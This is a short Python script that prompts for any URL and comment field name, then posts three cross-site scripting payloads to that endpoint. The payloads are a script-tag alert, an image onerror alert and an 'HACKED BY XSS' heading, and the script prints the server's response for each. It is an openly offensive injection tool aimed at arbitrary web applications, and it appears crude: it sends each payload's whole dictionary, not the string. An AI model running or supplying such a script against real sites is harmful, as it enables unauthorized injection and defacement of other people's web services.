
import requests



base = input("enter a url with endpoint :: ")
obj_name = input("object name of of the comment :: ")
payloads = [
    {"payload": "<script>alert('server was hacked by xss by bash_chokey')</script>", "type": "script-tag"},
    {"payload": "<img src=x onerror=\"alert('server was hacked by xss by choke')\">", "type": "event-handler"},
    {"payload": "<h1>HACKED BY XSS </h1>", "type": "html-injection"}
]

def xss(base,payloads,obj_name):
    
    
    for payload in payloads:

        res = requests.post(f"{base}",
              
              json={f"{obj_name}":payload,"password":"12345xdksess3"}
              )

        status = res.status_code
        body = res.text
       
        #return status,body
        
        if status == 200:

            print("send payload ",payload)
            print("body is :: ",body)
        elif status == 403:
             print("status is ",status)
        elif status == 500:
             print("server not alive",status)
        else:
 
            print("payload not sended..")
            print(body)               

       
result = xss(base,payloads,obj_name)

print(result)

